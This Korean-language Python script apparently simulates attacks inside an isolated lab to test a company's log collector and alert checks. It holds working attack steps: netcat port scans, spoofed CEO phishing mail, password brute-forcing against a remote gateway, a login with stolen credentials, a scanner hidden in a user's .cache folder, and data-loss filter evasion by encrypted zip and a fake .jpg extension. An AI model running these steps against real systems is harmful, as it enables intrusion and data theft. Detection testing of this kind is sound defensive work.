"""공격과 설정 실수 흉내: 운영 수집기(plantcollect)와 아침 점검이 알아채는지 보려고 실습망 안에서만 일을 벌인다.

    python tools/attack.py            # 위의 여섯(아래 표에서 `*` 없는 것)
    python tools/attack.py scan       # 하나만(아래 이름)

| 이름 | 하는 일 | 수집기가 내야 하는 것 |
|---|---|---|
| scan | 침해된 `app`이 다른 구역의 서버 포트를 훑는다 | 방화벽 상(사내에서 포트 탐색) |
| spoof-ip | 밖에서 관리 구역 주소로 꾸민 패킷을 보낸다 | 방화벽 중(출발지 위조) |
| phishing | 밖에서 사장 주소로 꾸민 메일 세 통을 보낸다 | 메일보안 하(사칭 거절) |
| bruteforce | 밖에서 원격 접속 비밀번호를 여섯 번 틀린다 | VPN 중(로그인 실패 반복) |
| no-rule | 규칙을 빠뜨린 채 백업 서버가 `app:445`를 여섯 번 부른다 | 방화벽 중(같은 곳으로 반복 차단) |
| bad-spf | DNS의 SPF 기록에 중계 주소를 잘못 적은 채 정상 메일을 보낸다(끝나면 되돌린다) | 메일보안 중(발신 인증 일부가 깨짐) |
| bad-dmarc `*` | SPF와 DKIM 공개 열쇠를 함께 틀리게 한 채 정상 메일을 보낸다(끝나면 되돌린다) | 메일보안 상(우리 메일이 거절됨) |
| breach `*` | 밖에서 비밀번호를 열두 번 틀리고, 막힘이 풀리면(5분 남짓) 훔친 계정으로 로그인해 **가상 데스크톱 연결을 열어 두고**(E1, 3초마다 nop), 데스크톱 컨테이너 안에서 extworker 계정으로 안을 훑는다(20초 간격 반복, 최대 `HOLD_SEC`초) | VPN 상(실패 뒤 성공), 방화벽 상(사내에서 포트 탐색), `remote` 로그에 연결 줄, 데스크톱 프로그램 목록에 탐색 프로그램 |

| dlp-stolen `*` | `breach` 를 한 뒤, 데스크톱에서 다른 직원(choi.mj) 이름으로 대외비 도면을 네 통 밖으로 보낸다 | 반출 상(차단 3건 이상), 보낸 컴퓨터가 데스크톱 |
| dlp-mistake `*` | 승인된 반출(EX-2026-021)인데 받는 도메인을 한 글자 틀린 채 세 통을 보내 차단되고, 15초 뒤 바른 주소로 다시 보내 나간다 | 반출 상(차단 3건, approval_near=받는 곳 다름) |
| dlp-evade `*` | 대외비 도면이 차단되자 암호 압축, 확장자 변경(.jpg)으로 다시 보낸다(보류 둘이 보류 큐에 남는다) | 반출 상(차단 뒤 보류) |
| dlp-approved `*` | 승인(EX-2026-022)된 협력사에 도면 24장을 여섯 장씩 네 통으로 나눠 보낸다 | 반출 기록 24개 허용, 파일 20개 이상 상(volume) |

`*`는 경보 조사 에이전트의 점검(`plant/agents/incident/live_check.py`)이 쓴다. 이름을 적을 때만 한다.
dlp-* 는 pc·desktop 컨테이너의 네트워크 이름공간을 빌려 relay:587 로 보낸다(그래서 relay 가 보는 보낸 컴퓨터가 진짜 그 주소다).
dlp-mistake·dlp-approved 는 dlp/approvals.toml 의 승인이 지금 시각에 유효해야 한다(시연용 승인은 2027-12-31까지로 길게 두었다. 지나 있으면 '실패'로 알려 준다).
dlp-stolen 은 `breach` 를 그대로 쓰므로 6분쯤 걸린다. dlp-evade 가 남긴 보류 메일은 `docker compose --env-file .secrets/lab.env exec relay postsuper -d ALL hold` 로 지운다.

상대는 모두 이 실습 환경의 컨테이너다. 바깥으로 나가는 길은 없다.
"""

from __future__ import annotations

import os
import subprocess
import sys
import time

from gen import GEN, GUAC_USER, ROOT, lab_env, load, write
from verify import compose, spoof_blocked
from verify_mail import STAFF, send
import dlp_lib as D
from dlp_lib import fixtures


def scan(lab: dict) -> str:
    app = next(h for h in lab["host"] if h["name"] == "app")
    targets = [(h["addr"], p) for h in lab["host"] if h["zone"] != app["zone"] for p in (22, 80, 443, 1433, 3389)]
    script = "".join(f"nc -z -w 1 {a} {p} 2>/dev/null & " for a, p in targets) + "wait; true"
    r = compose("exec", "-T", "app", "sh", "-c", script)
    return f"app에서 {len(targets)}곳 시도" if r.returncode == 0 else "실패: " + r.stderr.strip()[:200]


def spoof_ip(lab: dict) -> str:
    return "위조 패킷을 방화벽이 버림" if spoof_blocked(lab) else "실패: 위조 패킷이 걸리지 않음"


def phishing(lab: dict) -> str:
    mx = next(h["addr"] for h in lab["host"] if h["name"] == "mx")
    got = [send("attacker", mx, "25", "ceo@garampower.example", STAFF, "ceo@garampower.example", f"급한 송금 요청 {i}") for i in range(3)]
    return f"사칭 메일 3통 중 {sum(r['result'] == 'refused' for r in got)}통 거절됨"


def bruteforce(lab: dict) -> str:
    remote = next(h["addr"] for h in lab["host"] if h["name"] == "remote")
    code = f"""
import ssl, urllib.error, urllib.parse, urllib.request
ctx = ssl._create_unverified_context()  # 공격자는 인증서를 따지지 않는다
out = []
for i in range(6):
    data = urllib.parse.urlencode({{"username": "{GUAC_USER}", "password": f"guess{{i}}"}}).encode()
    try:
        out.append(urllib.request.urlopen("https://{remote}/api/tokens", data, timeout=10, context=ctx).status)
    except urllib.error.HTTPError as e:
        out.append(e.code)
print(*out)
"""
    r = subprocess.run(["docker", "run", "--rm", "--network", "container:netlab-attacker-net-1", "python:3.13-slim-bookworm",
                        "python", "-c", code], cwd=ROOT, capture_output=True, text=True, encoding="utf-8", errors="replace")
    return f"응답 {r.stdout.strip()} (429 = 게이트웨이가 주소를 막음)" if r.returncode == 0 else "실패: " + r.stderr.strip()[-200:]


def no_rule(lab: dict) -> str:
    app = next(h["addr"] for h in lab["host"] if h["name"] == "app")
    r = compose("exec", "-T", "backupsrv", "sh", "-c", f"for i in 1 2 3 4 5 6; do nc -z -w 1 {app} 445; done; true")
    return "백업 서버가 app:445를 6번 시도(첨부 백업 흐름이 규칙에 없음)" if r.returncode == 0 else "실패: " + r.stderr.strip()[:200]


def _reload_dns() -> None:
    """DNS를 다시 읽히고, 검사기가 기억하는 SPF 기록과 DKIM 열쇠도 비운다(안 비우면 DNS를 틀리게 해도 옛 열쇠로 통과한다)."""
    compose("restart", "dns", "rspamd")
    for _ in range(40):
        if compose("exec", "-T", "rspamd", "rspamadm", "control", "stat").returncode == 0:
            return
        time.sleep(1)


def _mail_with_bad_dns(lab: dict, what: str, *changes: tuple[str, str]) -> str:
    """DNS 기록을 틀리게 바꾼 채 정상 메일을 한 통 보내고, 끝나면 되돌린다."""
    relay = next(h["addr"] for h in lab["host"] if h["name"] == "relay")
    conf = GEN / "dnsmasq.conf"
    good = bad = conf.read_text(encoding="utf-8")
    for old, new in changes:
        if old not in bad:
            return f"실패: DNS 설정에 '{old[:40]}'이 없음"
        bad = bad.replace(old, new)
    try:
        write(conf, bad)
        _reload_dns()
        me = "alert@garampower.example"
        r = send("aihub", relay, "587", me, STAFF, me, f"{what} 틀린 채 보낸 정상 알림")
        time.sleep(5)  # 중계가 수신 서버로 넘기고 검사가 끝날 때까지
    finally:
        write(conf, good)
        _reload_dns()
    return "정상 메일 1통 보냄, DNS 기록은 되돌림" if r["result"] == "accepted" else f"실패: {r}"


def _bad_spf_record(lab: dict) -> tuple[str, str]:
    return f"ip4:{next(h['addr'] for h in lab['host'] if h['name'] == 'relay')} -all", "ip4:10.90.40.99 -all"


def bad_spf(lab: dict) -> str:
    return _mail_with_bad_dns(lab, "SPF가", _bad_spf_record(lab))


def bad_dmarc(lab: dict) -> str:
    # 공개 열쇠 이름(선택자)을 바꿔 두면 받는 쪽이 서명을 확인할 열쇠를 찾지 못한다(열쇠를 바꾸고 DNS를 안 고친 실수와 같다)
    return _mail_with_bad_dns(lab, "SPF와 DKIM이", _bad_spf_record(lab), ("=mail._domainkey.", "=mail-old._domainkey."))


BAN_SEC = 310  # 게이트웨이는 다섯 번 틀린 주소를 300초 막는다


def _outside_login(remote: str, passwords: list[str], code: str = "") -> list[str]:
    """밖(attacker)에서 원격 접속에 로그인해 본다. 응답 코드 목록. 비밀번호는 환경 변수로만 넘긴다."""
    script = f"""
import os, ssl, urllib.error, urllib.parse, urllib.request
ctx = ssl._create_unverified_context()
out = []
for pw in os.environ["TRY"].split("\\n"):
    data = urllib.parse.urlencode({{"username": "{GUAC_USER}", "password": pw, **({{"guac-totp": os.environ["CODE"]}} if os.environ["CODE"] else {{}})}}).encode()
    try:
        out.append(urllib.request.urlopen("https://{remote}/api/tokens", data, timeout=10, context=ctx).status)
    except urllib.error.HTTPError as e:
        out.append(e.code)
print(*out)
"""
    r = subprocess.run(["docker", "run", "--rm", "--network", "container:netlab-attacker-net-1", "-e", "TRY", "-e", "CODE",
                        "python:3.13-slim-bookworm", "python", "-c", script], cwd=ROOT, capture_output=True, text=True, encoding="utf-8",
                       errors="replace", env={**os.environ, "TRY": "\n".join(passwords), "CODE": code})
    return r.stdout.split()


# ---- E1(AI 12 4절): 침입을 현실에 맞춘다. 로그인 뒤 가상 데스크톱 연결을 실제로 열어 사고 동안 잡아 두고(게이트웨이에 연결 기록이 남는다),
# 탐색과 메일은 데스크톱 컨테이너 안에서 그 계정(extworker)으로 한다(데스크톱에 그 계정의 프로그램이 뜬다).
DESKTOP, DESKTOP_USER = "netlab-desktop-1", "extworker"
TUNNEL = "netlab-e1-tunnel"
SCAN_FILE = f"/home/{DESKTOP_USER}/.cache/netscan.py"
HOLD_SEC = 120  # 명령줄로 돌릴 때 연결·탐색을 잡아 두는 최대 초(스스로 끝난다). 실측 도구는 `breach_end`로 먼저 끈다


def _docker(*args: str, data: bytes | None = None, timeout: int | None = None) -> subprocess.CompletedProcess:
    return subprocess.run(["docker", *args], input=data, capture_output=True, timeout=timeout)


def breach_end() -> None:
    """연결을 닫고(로그아웃) 탐색을 끈다. 없으면 아무 일도 하지 않는다. 묵은 것은 정리만 하고 컨테이너는 다시 만들지 않는다."""
    _docker("stop", "-t", "8", TUNNEL)  # 닫기·로그아웃을 하고 끝난다(--rm)
    _docker("rm", "-f", TUNNEL)
    _docker("exec", "-u", DESKTOP_USER, DESKTOP, "pkill", "-f", "[n]etscan.py")


def login_hold(lab: dict, hold_sec: int = HOLD_SEC) -> str:
    """밖에서 비밀번호를 열두 번 틀리고, 막힘이 풀리면 로그인한 뒤 가상 데스크톱 연결을 열어 둔다(`hold_sec`초까지, 3초마다 nop)."""
    from verify_remote import TOTP_FILE, totp

    addr = {h["name"]: h["addr"] for h in lab["host"]}
    if not TOTP_FILE.exists():
        return "실패: 시험 계정의 2단계 인증이 등록되지 않음(tools/verify_remote.py를 먼저 돌린다)"
    breach_end()
    _outside_login(addr["remote"], [f"guess{i}" for i in range(12)])
    time.sleep(BAN_SEC)
    time.sleep(30 - time.time() % 30 + 1)  # 새 구간의 번호를 쓴다
    env = {**os.environ, "REMOTE": addr["remote"], "LOGIN_USER": GUAC_USER, "LOGIN_PASSWORD": lab_env()["GUAC_USER_PASSWORD"],
           "CODE": totp(TOTP_FILE.read_text(encoding="ascii").strip()), "HOLD_SEC": str(hold_sec)}
    r = subprocess.run(["docker", "run", "-d", "--rm", "--name", TUNNEL, "--network", "container:netlab-attacker-net-1", "-v", f"{ROOT / 'tools'}:/t:ro",
                        "-e", "REMOTE", "-e", "LOGIN_USER", "-e", "LOGIN_PASSWORD", "-e", "CODE", "-e", "HOLD_SEC",
                        "python:3.13-slim-bookworm", "python", "/t/tunnel_hold.py"], cwd=ROOT, capture_output=True, text=True, env=env)
    if r.returncode:
        return "실패: 연결을 띄우지 못함 " + r.stderr.strip()[-200:]
    seen = ""
    for _ in range(40):
        seen = _docker("logs", TUNNEL).stdout.decode(errors="replace")
        if "CONNECTED" in seen or "LOGIN 4" in seen or "CLOSED" in seen:
            break
        time.sleep(1)
    if "CONNECTED" not in seen:
        breach_end()
        return f"실패: 가상 데스크톱 연결이 열리지 않음 {seen.split()[-3:]}"
    return "12번 틀린 뒤 로그인하고 가상 데스크톱 연결을 열어 둠"


def desktop_scan(lab: dict, sec: int, interval: int = 20) -> str:
    """데스크톱 컨테이너 안에서 그 계정으로 다른 구역을 훑는 반복 스크립트를 `sec`초 동안(`interval`초 간격) 돌린다. 첫 번은 바로 한다."""
    here = next(h["zone"] for h in lab["host"] if h["name"] == "desktop")
    targets = [(h["addr"], p) for h in lab["host"] if h["zone"] != here for p in (22, 80, 443, 1433, 3389)]
    body = ("import socket, sys, time\nfrom concurrent.futures import ThreadPoolExecutor\n"
            f"T = {targets!r}\n"
            "def go(t):\n    with socket.socket() as s:\n        s.settimeout(1)\n        return s.connect_ex(t)\n"
            "end = time.time() + int(sys.argv[1])\n"
            "while True:\n    with ThreadPoolExecutor(32) as ex:\n        list(ex.map(go, T))\n"
            "    if time.time() + int(sys.argv[2]) >= end:\n        break\n    time.sleep(int(sys.argv[2]))\n")
    d = SCAN_FILE.rsplit("/", 1)[0]
    _docker("exec", "-u", DESKTOP_USER, DESKTOP, "mkdir", "-p", d)
    r = _docker("exec", "-i", "-u", DESKTOP_USER, DESKTOP, "sh", "-c", f"cat > {SCAN_FILE}", data=body.encode())
    if r.returncode == 0:
        r = _docker("exec", "-d", "-u", DESKTOP_USER, DESKTOP, "python3", SCAN_FILE, str(sec), str(interval))
    return f"데스크톱 안에서 {len(targets)}곳을 {interval}초 간격으로 {sec}초 동안 시도" if r.returncode == 0 else "실패: " + r.stderr.decode(errors="replace").strip()[-200:]


def breach(lab: dict, hold_sec: int = HOLD_SEC) -> str:
    done = login_hold(lab, hold_sec)
    if done.startswith("실패"):
        return done
    scan_msg = desktop_scan(lab, hold_sec)
    return f"{done}. {scan_msg}" if not scan_msg.startswith("실패") else scan_msg


def _dlp_send(source: str, lab: dict, sender: str, rcpt: str, subject: str, attachments, text: str = "자료입니다.") -> dict:
    return D.send_from(source, D.addr(lab, "relay"), sender, [rcpt], subject, text, attachments)


def _drawing(no: str) -> tuple[str, bytes]:
    return fixtures.drawing_name(no), fixtures.drawing_pdf(no)


def dlp_stolen(lab: dict, hold_sec: int = HOLD_SEC) -> str:
    """원격 접속 비밀번호를 여러 번 틀린 뒤 로그인(breach)하고, 가상 데스크톱 안에서 대외비 도면을 여러 통 보낸다(E1: 데스크톱 컨테이너 안에서 extworker 로)."""
    done = breach(lab, hold_sec)
    if done.startswith("실패"):
        return done
    t, got = D.tag(), []
    for i, no in enumerate(("GP-HRSG-0405", "GP-HRSG-0406", "GP-HRSG-0407", "GP-HRSG-0408")):
        name, pdf = _drawing(no)
        got.append(D.send_exec(DESKTOP, DESKTOP_USER, D.addr(lab, "relay"), "choi.mj@garampower.example", ["files@drop-share.example"],
                               f"도면 확인 부탁 {t}-{i}", "자료입니다.", [(name, pdf)]))
    blocked = sum(r["result"] == "refused" and r.get("code") == 550 for r in got)
    if blocked != len(got):
        return f"실패: 도면 {len(got)}통 중 {blocked}통만 차단됨 {got}"
    return f"{done}. 데스크톱({D.addr(lab, 'desktop')})에서 choi.mj 이름으로 대외비 도면 {len(got)}통을 보냈고 모두 차단됨"


def dlp_mistake(lab: dict) -> str:
    """승인된 반출을 받는 도메인 한 글자 틀리게 세 통 보냈다가(차단), 곧 바른 주소로 다시 보낸다(허용)."""
    if prob := D.approval_problem(["EX-2026-021"]):
        return f"실패: {prob}"
    t = D.tag()
    files = [_drawing("GP-HRSG-0412"), _drawing("GP-HRSG-0413")]
    for i, part in enumerate((files[:1], files[1:], files)):
        first = _dlp_send("pc", lab, "kim.ys@garampower.example", "design@hanbit-heavey.example", f"한빛중공업 검토용 도면 {i + 1} {t}", part)
        if not (first["result"] == "refused" and first.get("code") == 550):
            return f"실패: 틀린 주소가 차단되지 않음 {first}"
    time.sleep(15)
    second = _dlp_send("pc", lab, "kim.ys@garampower.example", "design@hanbit-heavy.example", f"한빛중공업 검토용 도면 {t}", files)
    if second["result"] != "accepted" or D.wait_partner(f"한빛중공업 검토용 도면 {t}") is None:
        return f"실패: 바른 주소로 보낸 메일이 나가지 않음 {second}"
    return "hanbit-heavey.example 로 보낸 세 통은 차단(승인은 받는 곳만 어긋남), 15초 뒤 hanbit-heavy.example 로 다시 보낸 것은 협력사에 도착"


def dlp_evade(lab: dict) -> str:
    """대외비 도면을 보내다 차단되자 암호 압축, 확장자 변경으로 같은 도면을 다시 보낸다."""
    t, held0 = D.tag(), D.held_ids()
    sender, rcpt = "lee.jh@garampower.example", "friend@drop-share.example"
    no = "GP-HRSG-0412"
    name, pdf = _drawing(no)
    a = _dlp_send("pc", lab, sender, rcpt, f"도면 {t}", [(name, pdf)])
    b = _dlp_send("pc", lab, sender, rcpt, f"도면(압축) {t}", [("자료.zip", fixtures.make_encrypted_zip([(name, pdf)], "pw1234"))])
    c = _dlp_send("pc", lab, sender, rcpt, f"사진 {t}", [("현장사진.jpg", pdf)])
    time.sleep(2)
    held = D.held_ids() - held0
    ok = a["result"] == "refused" and b["result"] == "accepted" and c["result"] == "accepted" and len(held) == 2
    if not ok:
        return f"실패: 차단 {a['result']}, 암호 압축 {b['result']}, 확장자 변경 {c['result']}, 새 보류 {len(held)}통"
    return "평문 도면 차단 → 암호 압축 보류 → .jpg 로 바꾼 도면 보류(보류 2통이 relay 의 보류 큐에 남음)"


def dlp_approved(lab: dict) -> str:
    """승인(EX-2026-022)된 협력사에 도면 24장을 여섯 장씩 네 통으로 보낸다. 모두 나가야 한다."""
    if prob := D.approval_problem(["EX-2026-022"]):
        return f"실패: {prob}"
    t, subjects = D.tag(), []
    nos = fixtures.DRAWINGS
    before = len(D.dlp_records())
    for i in range(4):
        subject = f"HRSG 납품 도면 {i + 1}/4 {t}"
        subjects.append(subject)
        r = _dlp_send("pc", lab, "park.sy@garampower.example", "design@hanbit-heavy.example", subject, [_drawing(n) for n in nos[i * 6:(i + 1) * 6]])
        if r["result"] != "accepted":
            return f"실패: {i + 1}번째 메일이 거절됨 {r}"
    recs = D.dlp_records()[before:]
    got = [s for s in subjects if D.wait_partner(s)]
    if len(got) != 4 or {x["approval"] for x in recs} != {"EX-2026-022"} or sum(len(x["files"]) for x in recs) != 24:
        return f"실패: 협력사 도착 {len(got)}/4, 승인 {sorted({str(x['approval']) for x in recs})}, 파일 {sum(len(x['files']) for x in recs)}개"
    return "도면 24장(네 통)이 모두 승인 EX-2026-022 로 허용되어 협력사에 도착"


ACTS = {"scan": scan, "spoof-ip": spoof_ip, "phishing": phishing, "bruteforce": bruteforce, "no-rule": no_rule, "bad-spf": bad_spf,
        "bad-dmarc": bad_dmarc, "breach": breach, "dlp-stolen": dlp_stolen, "dlp-mistake": dlp_mistake, "dlp-evade": dlp_evade,
        "dlp-approved": dlp_approved}
DEFAULT = ("scan", "spoof-ip", "phishing", "bruteforce", "no-rule", "bad-spf")


def main() -> int:
    names = sys.argv[1:] or list(DEFAULT)
    if bad := set(names) - set(ACTS):
        raise SystemExit(f"모르는 이름: {', '.join(sorted(bad))} (가능: {', '.join(ACTS)})")
    lab, failed = load(), 0
    for n in names:
        msg = ACTS[n](lab)
        if n in ("breach", "dlp-stolen") and not msg.startswith("실패"):
            msg += f" (연결과 탐색은 {HOLD_SEC}초 안에 스스로 끝난다)"
        failed += msg.startswith("실패")
        print(f"{n}: {msg}")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
